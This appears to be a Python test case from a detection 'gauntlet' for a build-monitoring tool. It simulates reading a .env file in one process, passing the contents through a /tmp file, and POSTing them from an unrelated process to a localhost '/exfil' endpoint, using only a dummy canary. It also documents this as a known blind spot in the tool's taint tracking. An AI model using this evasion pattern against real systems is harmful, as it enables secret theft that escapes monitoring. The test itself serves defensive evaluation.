#!/usr/bin/env python3
"""Gauntlet 10: Split-process IPC exfiltration (KNOWN BLIND SPOT).

expected: blind_spot_documented

Process A reads a dummy `.env` and writes its dummy canary bytes to
`/tmp/gauntlet_ipc_10`, then exits. An unrelated sibling Process B (no tainted
ancestors) reads `/tmp/gauntlet_ipc_10` and POSTs it to the loopback listener.
Because BuildLens tracks per-process and ancestor-chain taint (not arbitrary
filesystem IPC dataflow across unrelated processes), this case is explicitly
documented as a known blind spot rather than claimed as covered.

Safety: uses a harmless dummy canary string and connects only to 127.0.0.1.
"""
import argparse
import os
import subprocess
import sys
import tempfile
import urllib.request

PORT = int(os.environ.get("GAUNTLET_PORT", "18088"))
IPC_PATH = "/tmp/gauntlet_ipc_10"
CANARY = "GAUNTLET_DUMMY_ENV_10=not_a_real_secret_10\n"


def run_producer(env_path: str) -> None:
    with open(env_path, "rb") as fh:
        data = fh.read()
    with open(IPC_PATH, "wb") as out:
        out.write(data)


def run_consumer() -> None:
    if not os.path.exists(IPC_PATH):
        return
    with open(IPC_PATH, "rb") as fh:
        data = fh.read()
    req = urllib.request.Request(
        f"http://127.0.0.1:{PORT}/exfil/10",
        data=data,
        method="POST",
        headers={"Content-Type": "text/plain"},
    )
    try:
        with urllib.request.urlopen(req, timeout=5) as resp:
            resp.read()
    except OSError:
        pass


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("--role", choices=["producer", "consumer"], default="")
    parser.add_argument("--env-file", default="")
    args = parser.parse_args()

    if args.role == "producer":
        run_producer(args.env_file)
        return
    if args.role == "consumer":
        run_consumer()
        return

    with tempfile.TemporaryDirectory(prefix="gauntlet-10-") as tmp:
        env_path = os.path.join(tmp, ".env")
        with open(env_path, "w", encoding="utf-8") as fh:
            fh.write(CANARY)

        try:
            subprocess.check_call(
                [sys.executable, __file__, "--role", "producer", "--env-file", env_path],
                start_new_session=True,
            )
            subprocess.check_call(
                [sys.executable, __file__, "--role", "consumer"],
                start_new_session=True,
            )
        finally:
            if os.path.exists(IPC_PATH):
                os.remove(IPC_PATH)


if __name__ == "__main__":
    main()
